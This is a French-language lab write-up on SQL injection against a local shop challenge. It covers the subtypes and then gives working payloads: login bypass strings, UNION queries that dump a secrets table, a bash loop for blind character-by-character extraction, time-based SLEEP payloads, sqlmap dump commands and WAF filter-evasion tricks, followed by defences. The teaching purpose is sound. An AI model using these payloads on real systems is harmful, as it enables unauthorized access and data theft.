# SQL Injection (SQLi)

Challenge cible : **http://localhost:5001/** (boutique). Formulaire de connexion sur `/`, recherche produit sur `/products?search=`.

## Résumé

Une injection SQL survient quand une application insère ton texte directement dans une requête SQL au lieu de le traiter comme une simple donnée. Le moteur SQL exécute alors une partie de ce que TU as écrit comme si c'était du code légitime : tu peux changer la condition d'une requête, en greffer une seconde, ou faire fuiter des données d'une autre table — jusqu'à contourner une authentification ou lire une base entière sans aucun mot de passe.

## Sous-types

### In-band (la plus simple)
Le résultat de l'injection apparaît directement dans la réponse HTTP. Deux variantes : **error-based** (le message d'erreur SQL renvoyé par le serveur révèle des données) et **UNION-based** (on greffe un `UNION SELECT` qui ajoute les données voulues au résultat normal).

### Blind (aveugle)
Aucune donnée ni erreur n'apparaît dans la réponse, seulement un signal binaire. **Boolean-based** : la page change (ou pas) selon qu'une condition est vraie ou fausse. **Time-based** : on force un délai (`SLEEP()`) et on mesure le temps de réponse — utile quand même le comportement de la page ne change pas.

### Out-of-band (OOB)
La donnée volée ne repart ni dans la réponse ni par un délai, mais par un canal séparé : le SGBD est forcé à faire une requête DNS ou HTTP vers un serveur que l'attaquant contrôle (ex: `UTL_HTTP` sur Oracle, `xp_dirtree` sur MSSQL), et la donnée volée est encodée dans ce nom de domaine. Rare, utilisé quand in-band et blind sont tous les deux impossibles.

### Second-order
Le payload est stocké sans danger lors de la première requête (ex: un nom d'utilisateur à l'inscription), puis réutilisé tel quel, sans nouvel échappement, dans une requête SQL différente plus tard (ex: un export admin). L'injection "dort" entre les deux.

### NoSQL injection (apparentée)
Même logique sur des bases non-SQL (MongoDB...) : au lieu de casser une syntaxe SQL, on injecte des opérateurs (`{"$ne": null}`, `{"$gt": ""}`) via des champs JSON pour contourner un contrôle d'authentification ou un filtre.

## Comment ça marche

L'application construit sa requête SQL en collant directement ton texte dans la requête :

```sql
SELECT * FROM users WHERE username = '<toi>' AND password = '<toi>'
```

Si tu casses la syntaxe avec un `'`, tu peux réécrire la logique de la requête : ajouter des conditions toujours vraies (`OR 1=1`), fermer la requête avec `--` ou `#`, ou greffer une 2e requête avec `UNION SELECT`.

## 1. Identifier l'injection

Teste ces payloads dans un champ texte (ex: `search`, `username`) :

```
'
"
' OR '1'='1
' OR '1'='1' --
```

- Une erreur SQL qui apparaît → **error-based** possible.
- Le comportement change (plus de résultats, connexion acceptée) sans erreur → **boolean-based**.
- Rien ne change visiblement → tenter du **time-based**.

## 2. Auth bypass direct (login)

Sur `/`, dans le champ `username` :

```
admin' --
admin' #
' OR '1'='1' --
```

But : la requête devient `... WHERE username = 'admin' --' AND password='...'`, le `--` commente la suite → connecté sans connaître le mot de passe.

```bash
curl -s -X POST http://localhost:5001/ -d "username=admin' --" -d "password=x"
```

## 3. UNION-based (récupérer des données d'une autre table)

D'abord, trouver le nombre de colonnes avec `ORDER BY` :

```
1' ORDER BY 1-- -
1' ORDER BY 5-- -   (augmente jusqu'à l'erreur -> nb colonnes = dernier qui marche)
```

Puis injecter un `UNION SELECT` avec le même nombre de colonnes, sur `search` :

```
' UNION SELECT 1,2,3,4-- -
' UNION SELECT name,sqlite_version(),3,4 FROM sqlite_master WHERE type='table'-- -
' UNION SELECT label,value,3,4 FROM secrets-- -
```

En une ligne :

```bash
curl -s "http://localhost:5001/products?search=' UNION SELECT label,value,3,4 FROM secrets-- -"
```

## 4. Blind Boolean-Based (si rien ne s'affiche directement)

Comparer deux réponses :

```
' AND 1=1-- -   (vrai -> page normale)
' AND 1=2-- -   (faux -> page différente / vide)
```

Extraire caractère par caractère :

```
' AND substr((SELECT value FROM secrets LIMIT 1),1,1)='C'-- -
```

Script pour automatiser (adapter l'URL/paramètre) :

```bash
for i in $(seq 1 40); do
  for c in {a..z} {A..Z} {0..9} '_' '{' '}'; do
    r=$(curl -s "http://localhost:5001/products?search=' AND substr((SELECT value FROM secrets LIMIT 1),$i,1)='$c'-- -" | grep -c "Casque")
    if [ "$r" -gt 0 ]; then echo -n "$c"; break; fi
  done
done
```

## 5. Blind Time-Based (si aucune différence visible, même booléenne)

Sur SQLite : pas de `SLEEP()` natif, mais sur MySQL/Postgres classiques :

```sql
' AND SLEEP(5)-- -                         -- MySQL
'; SELECT pg_sleep(5)-- -                  -- PostgreSQL
' AND IF(1=1,SLEEP(5),0)-- -               -- MySQL conditionnel
```

Mesurer le temps de réponse :

```bash
time curl -s "http://localhost:5001/products?search=test' AND SLEEP(5)-- -"
```

## 6. Automatiser avec sqlmap

```bash
sqlmap -u "http://localhost:5001/products?search=test" --batch --dbs
sqlmap -u "http://localhost:5001/products?search=test" --batch -D main --tables
sqlmap -u "http://localhost:5001/products?search=test" --batch -D main -T secrets --dump
```

Sur le formulaire de login (POST) :

```bash
sqlmap -u "http://localhost:5001/" --data="username=admin&password=x" --batch
```

## 7. Commentaires et contournement de filtres

| Moteur | Commentaire |
|---|---|
| MySQL | `-- ` (avec espace), `#`, `/* */` |
| PostgreSQL | `--`, `/* */` |
| SQLite | `--`, `/* */` |
| MSSQL | `--`, `/* */` |

Contourner un filtre naïf qui bloque les espaces ou mots-clés :

```sql
/**/UNION/**/SELECT/**/           -- remplace les espaces
UniOn SeLeCt                       -- casse mélangée
UNI/**/ON SEL/**/ECT               -- coupe le mot-clé
%0a, %09, %0b                      -- autres séparateurs (newline, tab)
' OR 'a'='a                        -- évite le mot "OR" en majuscule si filtré bêtement
```

## Défense

- Toujours des **requêtes paramétrées** (placeholders `?` ou `%s` liés), jamais de concaténation de chaînes — la correction du challenge serait :

```python
# vulnérable : "SELECT * FROM users WHERE username = '%s'" % username
cur.execute("SELECT * FROM users WHERE username = ?", (username,))
```

- Un ORM avec requêtes préparées par défaut (SQLAlchemy, Django ORM...) élimine la classe de bug entière si on évite `.raw()` / `text()` avec concaténation.
- Principe du moindre privilège sur le compte SQL applicatif (pas de droits `DROP`, pas d'accès aux autres bases).
- Validation de type côté serveur en complément (un id doit être un entier), jamais comme unique protection.
- Un WAF peut aider en profondeur mais se contourne (voir contournement de filtres ci-dessus) — ce n'est jamais la correction, seulement une couche de plus.
